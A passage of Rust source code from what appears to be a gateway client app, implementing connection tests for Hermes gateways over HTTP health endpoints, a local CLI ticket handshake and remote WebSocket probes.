        .map(|v| v.trim().to_string())
}

pub fn build_snapshot(cfg: &IrisConfig, secrets: &dyn SecretStore) -> WorkspaceSnapshot {
    let hosts = cfg
        .hosts
        .iter()
        .map(|h| {
            let (token_set, token_error) = match secrets.has_secret(&h.secret_ref) {
                Ok(set) => (set, None),
                Err(err) => (false, Some(err.to_string())),
            };
            HostView {
                id: h.id.clone(),
                name: h.name.clone(),
                base_url: h.base_url.clone(),
                hermes_home: h.hermes_home.clone(),
                gateway_restart_command: h.gateway_restart_command.clone(),
                gateway_restart_timeout_secs: h.gateway_restart_timeout_secs,
                session_connection: h.session_connection,
                is_local: is_local_base_url(&h.base_url),
                token_set,
                token_env_var: env_var_of(&h.secret_ref),
                token_error,
            }
        })
        .collect();
    WorkspaceSnapshot {
        hosts,
        agents: cfg.agents.clone(),
        projects: cfg.projects.clone(),
    }
}

// --- Connection test ------------------------------------------------------------------------

#[derive(Debug, Clone, Copy, Serialize, PartialEq, Eq)]
#[serde(rename_all = "snake_case")]
pub enum ConnectionOutcome {
    /// The address is not a usable gateway URL.
    InvalidUrl,
    /// Nothing answered at the address.
    Unreachable,
    /// Something answered, but not like a Hermes gateway.
    NotAGateway,
    /// The gateway answered and refused the access token.
    TokenRejected,
    /// The gateway answered and needs an access token, but none was given.
    TokenRequired,
    /// The gateway answered and accepted the token, but reports a problem.
    Degraded,
    Healthy,
    /// Native local gateway connection succeeded via Hermes ticket handshake.
    NativeReady,
    /// Hermes CLI or configured Hermes home was not found on this computer.
    HermesNotFound,
    /// Hermes supports native tickets, but the local gateway is not running.
    GatewayNotRunning,
    /// Installed Hermes does not support native gateway tickets; switch to HTTP API mode.
    NativeUnsupportedUseHttp,
    /// The local Hermes gateway refused the native connection.
    Refused,
}

#[derive(Debug, Clone, Serialize, PartialEq, Eq)]
#[serde(rename_all = "camelCase")]
pub struct ConnectionTestResult {
    pub outcome: ConnectionOutcome,
    pub message: String,
    pub latency_ms: Option<u64>,
    pub version: Option<String>,
    pub status: Option<String>,
    /// True when the gateway confirmed the access token (not merely answered without one).
    pub token_checked: bool,
    /// Transport mode actually tested: `"native"` or `"http"`.
    pub transport_mode: String,
    /// Served named profiles reported by the gateway, when available.
    #[serde(default, skip_serializing_if = "Vec::is_empty")]
    pub profiles: Vec<String>,
    /// Whether the optional `iris-gateway-bridge` plugin answered on this gateway, when probed.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bridge_installed: Option<bool>,
    /// Installed `iris-gateway-bridge` plugin version reported by the gateway, when available.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub bridge_version: Option<String>,
}

impl ConnectionTestResult {
    fn new(outcome: ConnectionOutcome, message: impl Into<String>) -> Self {
        Self::with_mode(outcome, message, "http")
    }

    pub(crate) fn with_mode(
        outcome: ConnectionOutcome,
        message: impl Into<String>,
        transport_mode: &str,
    ) -> Self {
        Self {
            outcome,
            message: message.into(),
            latency_ms: None,
            version: None,
            status: None,
            token_checked: false,
            transport_mode: transport_mode.to_string(),
            profiles: Vec::new(),
            bridge_installed: None,
            bridge_version: None,
        }
    }
}

fn describe_request_error(err: &reqwest::Error) -> String {
    if err.is_timeout() {
        return "The gateway did not answer in time.".to_string();
    }
    let mut cause: Option<String> = None;
    let mut current = std::error::Error::source(err);
    while let Some(src) = current {
        cause = Some(src.to_string());
        current = src.source();
    }
    match cause {
        Some(cause) => format!("Could not connect: {cause}."),
        None => "Could not connect.".to_string(),
    }
}

fn status_reports_problem(status: &str) -> bool {
    let lower = status.to_lowercase();
    ["degraded", "error", "fail", "unhealthy", "down"]
        .iter()
        .any(|word| lower.contains(word))
}

fn is_auth_failure(status: StatusCode) -> bool {
    status == StatusCode::UNAUTHORIZED || status == StatusCode::FORBIDDEN
}

/// Check a gateway address and optional access token without saving anything.
///
/// `/health` (no token needed) tells whether a gateway is there; `/health/detailed` tells whether
/// the token is accepted. Gateways without `/health/detailed` are checked through the session list.
pub async fn probe_connection(
    client: &Client,
    base_url: &str,
    token: Option<&str>,
) -> ConnectionTestResult {
    let base = match validate_base_url(base_url) {
        Ok(base) => base,
        Err(message) => return ConnectionTestResult::new(ConnectionOutcome::InvalidUrl, message),
    };
    let token = token.map(str::trim).filter(|t| !t.is_empty());
    let started = Instant::now();

    let basic = match crate::loopback::send(client.get(format!("{base}/health"))).await {
        Ok(resp) => resp,
        Err(err) => {
            return ConnectionTestResult::new(
                ConnectionOutcome::Unreachable,
                describe_request_error(&err),
            )
        }
    };
    let latency_ms = started.elapsed().as_millis() as u64;
    let basic_status = basic.status();
    if !basic_status.is_success() {
        let mut result = ConnectionTestResult::new(
            ConnectionOutcome::NotAGateway,
            format!(
                "Something answered at this address, but /health returned HTTP {}. Check the address and port.",
                basic_status.as_u16()
            ),
        );
        result.latency_ms = Some(latency_ms);
        return result;
    }
    let Ok(basic_body) = read_json_body::<Value>(basic, MAX_HEALTH_BYTES).await else {
        let mut result = ConnectionTestResult::new(
            ConnectionOutcome::NotAGateway,
            "Something answered at this address, but not like a Hermes gateway. Check the address and port.",
        );
        result.latency_ms = Some(latency_ms);
        return result;
    };
    let mut version = basic_body
        .get("version")
        .and_then(Value::as_str)
        .map(ToString::to_string);
    let mut status = basic_body
        .get("status")
        .and_then(Value::as_str)
        .map(ToString::to_string);

    let finish = |outcome: ConnectionOutcome,
                  message: String,
                  token_checked: bool,
                  version: Option<String>,
                  status: Option<String>| ConnectionTestResult {
        outcome,
        message,
        latency_ms: Some(latency_ms),
        version,
        status,
        token_checked,
        transport_mode: "http".to_string(),
        profiles: Vec::new(),
        bridge_installed: None,
        bridge_version: None,
    };

    let mut detailed_req = client.get(format!("{base}/health/detailed"));
    if let Some(tok) = token {
        detailed_req = detailed_req.header(AUTHORIZATION, format!("Bearer {tok}"));
    }
    let detailed = match crate::loopback::send(detailed_req).await {
        Ok(resp) => resp,
        Err(err) => {
            return finish(
                ConnectionOutcome::Degraded,
                format!(
                    "The gateway answered, but its detailed health check failed. {}",
                    describe_request_error(&err)
                ),
                false,
                version,
                status,
            )
        }
    };
    let code = detailed.status();

    if is_auth_failure(code) {
        return if token.is_some() {
            finish(
                ConnectionOutcome::TokenRejected,
                "The gateway is reachable, but it rejected the access token.".to_string(),
                true,
                version,
                status,
            )
        } else {
            finish(
                ConnectionOutcome::TokenRequired,
                "The gateway is reachable and needs an access token. None is set.".to_string(),
                false,
                version,
                status,
            )
        };
    }

    if code == StatusCode::NOT_FOUND || code == StatusCode::METHOD_NOT_ALLOWED {
        // Older gateway without /health/detailed: confirm the token through the session list.
        let Some(tok) = token else {
            return finish(
                ConnectionOutcome::Healthy,
                "The gateway is reachable. No access token was given, so access was not checked."
                    .to_string(),
                false,
                version,
                status,
            );
        };
        let sessions = crate::loopback::send(
            client
                .get(format!("{base}/api/sessions?limit=1"))
                .header(AUTHORIZATION, format!("Bearer {tok}")),
        )
        .await;
        return match sessions {
            Ok(resp) if is_auth_failure(resp.status()) => finish(
                ConnectionOutcome::TokenRejected,
                "The gateway is reachable, but it rejected the access token.".to_string(),
                true,
                version,
                status,
            ),
            Ok(resp) if resp.status().is_success() => finish(
                ConnectionOutcome::Healthy,
                "The gateway is reachable and accepted the access token.".to_string(),
                true,
                version,
                status,
            ),
            _ => finish(
                ConnectionOutcome::Healthy,
                "The gateway is reachable, but this gateway version gave no way to check the access token."
                    .to_string(),
                false,
                version,
                status,
            ),
        };
    }

    if !code.is_success() {
        return finish(
            ConnectionOutcome::Degraded,
            format!(
                "The gateway is reachable, but its detailed health check returned HTTP {}.",
                code.as_u16()
            ),
            false,
            version,
            status,
        );
    }

    if let Ok(body) = read_json_body::<Value>(detailed, MAX_HEALTH_BYTES).await {
        if let Some(v) = body.get("version").and_then(Value::as_str) {
            version = Some(v.to_string());
        }
        if let Some(s) = body.get("status").and_then(Value::as_str) {
            status = Some(s.to_string());
        }
    }
    let token_checked = token.is_some();
    if let Some(problem) = status.clone().filter(|s| status_reports_problem(s)) {
        return finish(
            ConnectionOutcome::Degraded,
            format!("The gateway is reachable, but it reports status \"{problem}\"."),
            token_checked,
            version,
            status,
        );
    }
    let message = if token_checked {
        "The HTTP API gateway is healthy and accepted the access token."
    } else {
        "The HTTP API gateway is healthy. It answered without an access token."
    };
    finish(
        ConnectionOutcome::Healthy,
        message.to_string(),
        token_checked,
        version,
        status,
    )
}

/// Result of minting a `native-http` ticket from `hermes gateway tickets --serve --json`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) enum NativeTicketHandshake {
    Ready { api_origin: String, ticket: String },
    Absent(String),
    Refused(String),
}

/// Injectable local Hermes CLI prober for Native mode connection tests.
pub(crate) trait NativeConnectionProber: Send + Sync {
    fn probe_tickets(
        &self,
        hermes_home: Option<&str>,
    ) -> Result<Option<(PathBuf, String, Option<i32>)>, String>;

    fn attach_readonly(&self, bin: &Path, hermes_home: Option<&str>) -> Result<String, String>;

    fn verify_ticket_handshake(
        &self,
        bin: &Path,
        hermes_home: Option<&str>,
        expected_instance_id: &str,
    ) -> Result<NativeTicketHandshake, String>;
}

pub(crate) const NATIVE_PROBE_CLI_TIMEOUT: Duration = Duration::from_secs(15);
pub(crate) const NATIVE_ATTACH_CLI_TIMEOUT: Duration = Duration::from_secs(15);
pub(crate) const NATIVE_HANDSHAKE_CLI_TIMEOUT: Duration = Duration::from_secs(15);
const NATIVE_TIMEOUT_MESSAGE: &str = "Hermes did not answer in time. Check that the local Hermes CLI and gateway are not stuck, try again, or switch Connection mode under Advanced to HTTP API — older mode (:8642).";

pub(crate) struct CliNativeConnectionProber;

impl CliNativeConnectionProber {
    fn run_cli_with_timeout(
        bin: &Path,
        args: &[&str],
        hermes_home: Option<&str>,
        timeout: Duration,
    ) -> Result<(String, Option<i32>), std::io::Error> {
        let mut cmd = Command::new(bin);
        cmd.args(args);
        if let Some(home) = clean_optional(hermes_home) {
            cmd.env("HERMES_HOME", home);
        }
        cmd.stdin(Stdio::null());
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::null());
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(CREATE_NO_WINDOW);
        }
        let mut child = cmd.spawn()?;
        let stdout_pipe = child.stdout.take();
        let reader = std::thread::spawn(move || {
            let mut buf = Vec::new();
            if let Some(mut pipe) = stdout_pipe {
                let _ = pipe.read_to_end(&mut buf);
            }
            buf
        });
        let deadline = Instant::now() + timeout;
        let status = loop {
            if let Some(status) = child.try_wait()? {
                break Some(status);
            }
            if Instant::now() >= deadline {
                let _ = child.kill();
                let _ = child.wait();
                let _ = reader.join();
                return Err(std::io::Error::new(
                    std::io::ErrorKind::TimedOut,
                    NATIVE_TIMEOUT_MESSAGE,
                ));
            }
            std::thread::sleep(Duration::from_millis(15));
        };
        let bytes = reader.join().unwrap_or_default();
        Ok((
            String::from_utf8_lossy(&bytes).into_owned(),
            status.and_then(|s| s.code()),
        ))
    }

    fn verify_ticket_handshake_with_timeout(
        bin: &Path,
        hermes_home: Option<&str>,
        expected_instance_id: &str,
        timeout: Duration,
    ) -> Result<NativeTicketHandshake, String> {
        let mut cmd = Command::new(bin);
        cmd.args(["--profile", "default", "gateway", "tickets", "--serve", "--json"]);
        if let Some(home) = clean_optional(hermes_home) {
            cmd.env("HERMES_HOME", home);
        }
        cmd.stdin(Stdio::piped());
        cmd.stdout(Stdio::piped());
        cmd.stderr(Stdio::null());
        #[cfg(windows)]
        {
            use std::os::windows::process::CommandExt;
            cmd.creation_flags(CREATE_NO_WINDOW);
        }
        let mut child = cmd
            .spawn()
            .map_err(|e| format!("could not start Hermes ticket process ({e})"))?;
        let stdin = child.stdin.take();
        let stdout_pipe = child
            .stdout
            .take()
            .ok_or_else(|| "Hermes ticket process had no stdout".to_string())?;
        let expected = expected_instance_id.to_string();
        let (tx, rx) = mpsc::channel();
        let worker = std::thread::spawn(move || {
            let mut stdin = stdin;
            let mut stdout = BufReader::new(stdout_pipe);
            let mut hello_line = String::new();
            let res = (|| -> Result<NativeTicketHandshake, String> {
                let read = stdout
                    .read_line(&mut hello_line)
                    .map_err(|e| format!("could not read tickets --serve hello ({e})"))?;
                if read == 0 {
                    return Err("Hermes ticket process closed before saying hello".to_string());
                }
                let endpoint = match parse_serve_hello(&hello_line)? {
                    HelloVerdict::Ready(ep) => ep,
                    HelloVerdict::Error { code, message, .. } => {
                        return if code == "absent" {
                            Ok(NativeTicketHandshake::Absent(message))
                        } else {
                            Ok(NativeTicketHandshake::Refused(message))
                        };
                    }
                };
                if !expected.is_empty() && endpoint.instance_id != expected {
                    return Ok(NativeTicketHandshake::Refused(
                        "The local Hermes gateway restarted during the connection test. Try again."
                            .to_string(),
                    ));
                }
                let req = "{\"id\":1,\"purpose\":\"native-http\"}\n";
                if let Some(pipe) = stdin.as_mut() {
                    pipe.write_all(req.as_bytes())
                        .and_then(|()| pipe.flush())
                        .map_err(|e| format!("could not request native-http ticket ({e})"))?;
                }
                let mut reply_line = String::new();
                let reply_len = stdout
                    .read_line(&mut reply_line)
                    .map_err(|e| format!("could not read native-http ticket reply ({e})"))?;
                if reply_len == 0 {
                    return Err("Hermes ticket process closed before issuing a ticket".to_string());
                }
                match parse_ticket_reply(&reply_line, 1)? {
                    TicketReply::Ok { ticket, .. } => Ok(NativeTicketHandshake::Ready {
                        api_origin: endpoint.api_origin,
                        ticket,
                    }),
                    TicketReply::Error { code, message } => {
                        if code == "absent" {
                            Ok(NativeTicketHandshake::Absent(message))
                        } else {
                            Ok(NativeTicketHandshake::Refused(message))
                        }
                    }
                }
            })();
            drop(stdin);
            let _ = tx.send(res);
        });

        let result = match rx.recv_timeout(timeout) {
            Ok(res) => {
                let deadline = Instant::now() + Duration::from_millis(600);
                while Instant::now() < deadline {
                    if let Ok(Some(_)) = child.try_wait() {
                        break;
                    }
                    std::thread::sleep(Duration::from_millis(20));
                }
                let _ = child.kill();
                let _ = child.wait();
                res
            }
            Err(_) => {
                let _ = child.kill();
                let _ = child.wait();
                Err(NATIVE_TIMEOUT_MESSAGE.to_string())
            }
        };
        let _ = worker.join();
        result
    }
}

impl NativeConnectionProber for CliNativeConnectionProber {
    fn probe_tickets(
        &self,
        hermes_home: Option<&str>,
    ) -> Result<Option<(PathBuf, String, Option<i32>)>, String> {
        let mut last_err: Option<String> = None;
        for candidate in hermes_candidates(hermes_home) {
            if candidate.components().count() > 1 && !candidate.is_file() {
                continue;
            }
            match Self::run_cli_with_timeout(
                &candidate,
                &["gateway", "tickets", "--probe", "--json"],
                hermes_home,
                NATIVE_PROBE_CLI_TIMEOUT,
            ) {
                Ok((stdout, code)) => return Ok(Some((candidate, stdout, code))),
                Err(err) if err.kind() == std::io::ErrorKind::NotFound => continue,
                Err(err) => {
                    last_err = Some(err.to_string());
                    break;
                }
            }
        }
        if let Some(err) = last_err {
            Err(err)
        } else {
            Ok(None)
        }
    }

    fn attach_readonly(&self, bin: &Path, hermes_home: Option<&str>) -> Result<String, String> {
        let (stdout, _) = Self::run_cli_with_timeout(
            bin,
            &["--profile", "default", "gateway", "attach", "--json"],
            hermes_home,
            NATIVE_ATTACH_CLI_TIMEOUT,
        )
        .map_err(|e| e.to_string())?;
        Ok(stdout)
    }

    fn verify_ticket_handshake(
        &self,
        bin: &Path,
        hermes_home: Option<&str>,
        expected_instance_id: &str,
    ) -> Result<NativeTicketHandshake, String> {
        Self::verify_ticket_handshake_with_timeout(
            bin,
            hermes_home,
            expected_instance_id,
            NATIVE_HANDSHAKE_CLI_TIMEOUT,
        )
    }
}

/// Test a local Hermes gateway in **Native** mode without ever probing HTTP `:8642` and
/// without starting a stopped gateway.
pub(crate) async fn probe_native_connection_with(
    client: &Client,
    hermes_home: Option<&str>,
    prober: std::sync::Arc<dyn NativeConnectionProber>,
) -> ConnectionTestResult {
    probe_native_connection_with_timeouts(
        client,
        hermes_home,
        prober,
        NATIVE_PROBE_CLI_TIMEOUT + Duration::from_secs(2),
        NATIVE_ATTACH_CLI_TIMEOUT + Duration::from_secs(2),
        NATIVE_HANDSHAKE_CLI_TIMEOUT + Duration::from_secs(2),
    )
    .await
}

pub(crate) async fn probe_native_connection_with_timeouts(
    client: &Client,
    hermes_home: Option<&str>,
    prober: std::sync::Arc<dyn NativeConnectionProber>,
    probe_timeout: Duration,
    attach_timeout: Duration,
    handshake_timeout: Duration,
) -> ConnectionTestResult {
    let clean_home = clean_optional(hermes_home);
    if let Some(ref explicit) = clean_home {
        if !Path::new(explicit).is_dir() {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::HermesNotFound,
                format!(
                    "The configured Hermes home folder does not exist: {explicit}. Update Hermes home under Advanced, or leave it empty to use ~/.hermes."
                ),
                "native",
            );
        }
    }

    let started = Instant::now();
    let home_for_probe = clean_home.clone();
    let prober_for_probe = std::sync::Arc::clone(&prober);
    let probe_res = tokio::time::timeout(
        probe_timeout,
        tokio::task::spawn_blocking(move || {
            prober_for_probe.probe_tickets(home_for_probe.as_deref())
        }),
    )
    .await;

    let (bin, probe) = match probe_res {
        Ok(Ok(Ok(Some((bin, stdout, code))))) => match parse_probe(&stdout, code) {
            ProbeOutcome::Supported(probe) => (bin, probe),
            ProbeOutcome::Unsupported(reason) => {
                return ConnectionTestResult::with_mode(
                    ConnectionOutcome::NativeUnsupportedUseHttp,
                    format!(
                        "This Hermes installation does not support native gateway connections ({reason}). Switch Connection mode under Advanced to HTTP API — older mode (:8642), or update Hermes."
                    ),
                    "native",
                );
            }
            ProbeOutcome::Indeterminate(reason) => {
                return ConnectionTestResult::with_mode(
                    ConnectionOutcome::Refused,
                    format!(
                        "Could not verify Hermes native ticket support ({reason}). Try again, or switch Connection mode under Advanced to HTTP API — older mode (:8642)."
                    ),
                    "native",
                );
            }
        },
        Ok(Ok(Ok(None))) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::HermesNotFound,
                "Hermes CLI was not found on this computer. Install Hermes (or check PATH / Hermes home under Advanced), or switch Connection mode to HTTP API — older mode (:8642).",
                "native",
            );
        }
        Ok(Ok(Err(err))) => {
            let msg = if err.contains("did not answer in time") {
                NATIVE_TIMEOUT_MESSAGE.to_string()
            } else {
                format!("Could not run Hermes to verify native connection ({err}).")
            };
            return ConnectionTestResult::with_mode(ConnectionOutcome::Refused, msg, "native");
        }
        Ok(Err(join_err)) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                format!("Native connection probe failed ({join_err})."),
                "native",
            );
        }
        Err(_) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                NATIVE_TIMEOUT_MESSAGE,
                "native",
            );
        }
    };

    let bin_for_attach = bin.clone();
    let home_for_attach = clean_home.clone();
    let prober_for_attach = std::sync::Arc::clone(&prober);
    let attach_res = tokio::time::timeout(
        attach_timeout,
        tokio::task::spawn_blocking(move || {
            prober_for_attach.attach_readonly(&bin_for_attach, home_for_attach.as_deref())
        }),
    )
    .await;

    let (endpoint, restart_wait) = match attach_res {
        Ok(Ok(Ok(stdout))) => match parse_attach_verdict(&stdout) {
            Ok(AttachVerdict::Ready {
                endpoint,
                restart_wait,
            }) => (endpoint, restart_wait),
            Ok(AttachVerdict::Absent { .. }) => {
                let message = if probe.windows_service_session {
                    SERVICE_SESSION_NOT_RUNNING.to_string()
                } else {
                    "Hermes is installed and supports native connections, but the local gateway is not running. Start it with `hermes gateway start` and test again.".to_string()
                };
                return ConnectionTestResult::with_mode(
                    ConnectionOutcome::GatewayNotRunning,
                    message,
                    "native",
                );
            }
            Ok(AttachVerdict::Refused { message, .. }) => {
                return ConnectionTestResult::with_mode(
                    ConnectionOutcome::Refused,
                    format!(
                        "{message}. Native connections never fall back to HTTP :8642; check the gateway or switch Connection mode under Advanced if needed."
                    ),
                    "native",
                );
            }
            Err(reason) => {
                return ConnectionTestResult::with_mode(
                    ConnectionOutcome::Refused,
                    format!("The local Hermes gateway returned an unreadable attach answer ({reason})."),
                    "native",
                );
            }
        },
        Ok(Ok(Err(err))) => {
            let msg = if err.contains("did not answer in time") {
                NATIVE_TIMEOUT_MESSAGE.to_string()
            } else {
                format!("Could not check the local Hermes gateway ({err}).")
            };
            return ConnectionTestResult::with_mode(ConnectionOutcome::Refused, msg, "native");
        }
        Ok(Err(join_err)) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                format!("Native attach check failed ({join_err})."),
                "native",
            );
        }
        Err(_) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                NATIVE_TIMEOUT_MESSAGE,
                "native",
            );
        }
    };

    let instance_id = endpoint.instance_id.clone();
    let bin_for_ticket = bin.clone();
    let home_for_ticket = clean_home.clone();
    let ticket_res = tokio::time::timeout(
        handshake_timeout,
        tokio::task::spawn_blocking(move || {
            prober.verify_ticket_handshake(&bin_for_ticket, home_for_ticket.as_deref(), &instance_id)
        }),
    )
    .await;

    let (api_origin, ticket) = match ticket_res {
        Ok(Ok(Ok(NativeTicketHandshake::Ready { api_origin, ticket }))) => (api_origin, ticket),
        Ok(Ok(Ok(NativeTicketHandshake::Absent(message)))) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::GatewayNotRunning,
                message,
                "native",
            );
        }
        Ok(Ok(Ok(NativeTicketHandshake::Refused(message)))) => {
            return ConnectionTestResult::with_mode(ConnectionOutcome::Refused, message, "native");
        }
        Ok(Ok(Err(err))) => {
            let msg = if err.contains("did not answer in time") {
                NATIVE_TIMEOUT_MESSAGE.to_string()
            } else {
                format!("Native gateway ticket handshake failed ({err}).")
            };
            return ConnectionTestResult::with_mode(ConnectionOutcome::Refused, msg, "native");
        }
        Ok(Err(join_err)) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                format!("Native gateway ticket handshake failed ({join_err})."),
                "native",
            );
        }
        Err(_) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::Refused,
                NATIVE_TIMEOUT_MESSAGE,
                "native",
            );
        }
    };

    let status_url = format!("{}/api/status", api_origin.trim_end_matches('/'));
    let resp = match crate::loopback::send(
        client
            .get(&status_url)
            .header(AUTHORIZATION, format!("Bearer {ticket}")),
    )
    .await
    {
        Ok(resp) => resp,
        Err(err) => {
            return ConnectionTestResult::with_mode(
                ConnectionOutcome::GatewayNotRunning,
                format!(
                    "Hermes issued a native ticket, but the local gateway's native endpoint did not answer. {}",
                    describe_request_error(&err)
                ),
                "native",
            );
        }
    };
    let latency_ms = started.elapsed().as_millis() as u64;
    if is_auth_failure(resp.status()) {
        return ConnectionTestResult {
            outcome: ConnectionOutcome::Refused,
            message: "The local Hermes gateway rejected the native session ticket.".to_string(),
            latency_ms: Some(latency_ms),
            version: None,
            status: None,
            token_checked: false,
            transport_mode: "native".to_string(),
            profiles: Vec::new(),
            bridge_installed: None,
            bridge_version: None,
        };
    }
    if !resp.status().is_success() {
        return ConnectionTestResult {
            outcome: ConnectionOutcome::Refused,
            message: format!(
                "The local Hermes gateway native status check returned HTTP {}.",
                resp.status().as_u16()
            ),
            latency_ms: Some(latency_ms),
            version: None,
            status: None,
            token_checked: false,
            transport_mode: "native".to_string(),
            profiles: Vec::new(),
            bridge_installed: None,
            bridge_version: None,
        };
    }

    let body = read_json_body::<Value>(resp, MAX_HEALTH_BYTES).await.ok();
    let running = body
        .as_ref()
        .and_then(|v| v.get("gateway_running"))
        .and_then(Value::as_bool)
        .unwrap_or(true);
    if !running {
        return ConnectionTestResult {
            outcome: ConnectionOutcome::GatewayNotRunning,
            message: "The local Hermes gateway reports that it is not running. Start it with `hermes gateway start` and test again.".to_string(),
            latency_ms: Some(latency_ms),
            version: None,
            status: Some("offline".to_string()),
            token_checked: false,
            transport_mode: "native".to_string(),
            profiles: Vec::new(),
            bridge_installed: None,
            bridge_version: None,
        };
    }
    let version = body
        .as_ref()
        .and_then(|v| {
            v.get("version")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty() && !s.eq_ignore_ascii_case("unknown"))
                .or_else(|| {
                    v.get("release_date")
                        .and_then(Value::as_str)
                        .filter(|s| !s.is_empty())
                })
        })
        .map(ToString::to_string);
    let status = body
        .as_ref()
        .and_then(|v| {
            v.get("overall")
                .or_else(|| v.get("gateway_state"))
                .and_then(Value::as_str)
        })
        .map(ToString::to_string)
        .or_else(|| Some(if restart_wait { "draining" } else { "ok" }.to_string()));
    let profiles = body
        .as_ref()
        .map(extract_gateway_profiles)
        .unwrap_or_default();
    let message = if restart_wait {
        "Native gateway connection is ready (gateway is currently restarting). No gateway key is required.".to_string()
    } else {
        "Native gateway connection is ready. No gateway key is required for local native connections.".to_string()
    };

    ConnectionTestResult {
        outcome: ConnectionOutcome::NativeReady,
        message,
        latency_ms: Some(latency_ms),
        version,
        status,
        token_checked: false,
        transport_mode: "native".to_string(),
        profiles,
        bridge_installed: None,
        bridge_version: None,
    }
}

/// Mode-aware connection test entry point: uses Native probing for local `auto` hosts and
/// HTTP `/health` + auth probing for remote hosts or local hosts in `api` mode.
#[allow(clippy::too_many_arguments)]
pub(crate) async fn test_host_connection_with(
    client: &Client,
    secrets: &dyn SecretStore,
    cfg: &IrisConfig,
    base_url: &str,
    entered_token: Option<&str>,
    host_id: Option<&str>,
    session_connection: Option<&str>,
    hermes_home: Option<&str>,
    prober: std::sync::Arc<dyn NativeConnectionProber>,
) -> ConnectionTestResult {
    let base = match validate_base_url(base_url) {
        Ok(base) => base,
        Err(message) => return ConnectionTestResult::new(ConnectionOutcome::InvalidUrl, message),
    };
    let saved_host = host_id.and_then(|id| cfg.hosts.iter().find(|h| h.id == id));
    let effective_conn = match session_connection.map(str::trim).filter(|s| !s.is_empty()) {
        Some(v) => SessionConnection::parse(v),
        None => saved_host
            .map(|h| h.session_connection)
            .unwrap_or(SessionConnection::Auto),
    };
    let env_forces_api = std::env::var("IRIS_SESSION_CONNECTION")
        .is_ok_and(|v| v.trim().eq_ignore_ascii_case("api"));
    let is_local = is_local_base_url(&base);

    if !env_forces_api && effective_conn != SessionConnection::Api && is_local {
        let effective_home = clean_optional(hermes_home)
            .or_else(|| saved_host.and_then(|h| clean_optional(h.hermes_home.as_deref())));
        return probe_native_connection_with(client, effective_home.as_deref(), prober).await;
    }

    if !env_forces_api && effective_conn == SessionConnection::Native && !is_local {
        return probe_remote_native_connection(client, secrets, cfg, &base, entered_token, host_id)
            .await;
    }

    test_connection(client, secrets, cfg, &base, entered_token, host_id).await
}

/// Read the JSON-RPC response matching `expected_id` from an open WebSocket probe, skipping any
/// unsolicited server notifications, with a bounded total timeout and frame size.
async fn read_ws_rpc_response<S>(
    socket: &mut S,
    expected_id: u64,
    timeout: Duration,
) -> Result<Result<Value, (Option<i64>, String)>, String>
where
    S: futures_util::Stream<Item = Result<WsMessage, WsError>> + Unpin,
{
    let deadline = tokio::time::Instant::now() + timeout;
    loop {
        let now = tokio::time::Instant::now();
        if now >= deadline {
            return Err("Remote gateway did not answer the WebSocket handshake in time.".to_string());
        }
        let next = tokio::time::timeout(deadline - now, socket.next())
            .await
            .map_err(|_| {
                "Remote gateway did not answer the WebSocket handshake in time.".to_string()
            })?;
        let Some(frame) = next else {
            return Err("Remote gateway closed the WebSocket before completing the handshake.".to_string());
        };
        let msg = frame.map_err(|err| format!("Remote gateway WebSocket read failed: {err}"))?;
        let text = match msg {
            WsMessage::Text(t) => t,
            WsMessage::Ping(_) | WsMessage::Pong(_) => continue,
            WsMessage::Close(_) => {
                return Err(
                    "Remote gateway closed the WebSocket before completing the handshake."
                        .to_string(),
                )
            }
            WsMessage::Binary(_) | WsMessage::Frame(_) => continue,
        };
        if text.len() > MAX_HEALTH_BYTES {
            return Err("Remote gateway returned an oversized WebSocket handshake frame.".to_string());
        }
        let Ok(parsed) = serde_json::from_str::<Value>(text.as_str()) else {
            continue;
        };
        if parsed.get("id").and_then(Value::as_u64) != Some(expected_id) {
            continue;
        }
        if let Some(err_obj) = parsed.get("error") {
            let code = err_obj.get("code").and_then(Value::as_i64);
            let message = err_obj
                .get("message")
                .and_then(Value::as_str)
                .unwrap_or("gateway rejected the handshake")
                .to_string();
            return Ok(Err((code, message)));
        }
        return Ok(Ok(parsed.get("result").cloned().unwrap_or(Value::Null)));
    }
}

/// Tests a remote native gateway (`https://` + `X-Hermes-Session-Token` +
/// `POST /api/webapp/socket-ticket?socket=gateway` + `wss://<host>/api/ws` `runtime.describe` +
/// bridge probe + `GET /api/status`) without following redirects and without sending a saved
/// token to a different address.
async fn probe_remote_native_connection(
    client: &Client,
    secrets: &dyn SecretStore,
    cfg: &IrisConfig,
    base_url: &str,
    entered: Option<&str>,
    host_id: Option<&str>,
) -> ConnectionTestResult {
    // Box the rustls WebSocket handshake future so callers like `web_server::dispatch_command`
    // do not absorb its state-machine size into their stack frame.
    Box::pin(probe_remote_native_connection_with(
        client, secrets, cfg, base_url, entered, host_id, None,
    ))
    .await
}

pub(crate) async fn probe_remote_native_connection_with(
    client: &Client,
    secrets: &dyn SecretStore,
    cfg: &IrisConfig,
    base_url: &str,
    entered: Option<&str>,
    host_id: Option<&str>,
    tls_connector: Option<tokio_tungstenite::Connector>,
) -> ConnectionTestResult {
    if !base_url.to_ascii_lowercase().starts_with("https://") {
        return ConnectionTestResult::with_mode(
            ConnectionOutcome::InvalidUrl,
            "Remote native gateway connections require an https:// address. Use HTTPS or switch this host to HTTP API (older mode).",
            "native",
        );
    }
    let entered = entered.filter(|t| !t.trim().is_empty());
    let saved = cfg
        .hosts
        .iter()
        .find(|h| entered.is_none() && Some(h.id.as_str()) == host_id)
        .and_then(|h| Some((h, secrets.get_secret(&h.secret_ref).ok().flatten()?)));
    let same_address = saved
        .as_ref()
        .is_some_and(|(h, _)| canonical_address(&h.base_url) == canonical_address(base_url));
    let token = match &saved {
        Some((_, token)) if same_address => Some(token.as_str()),
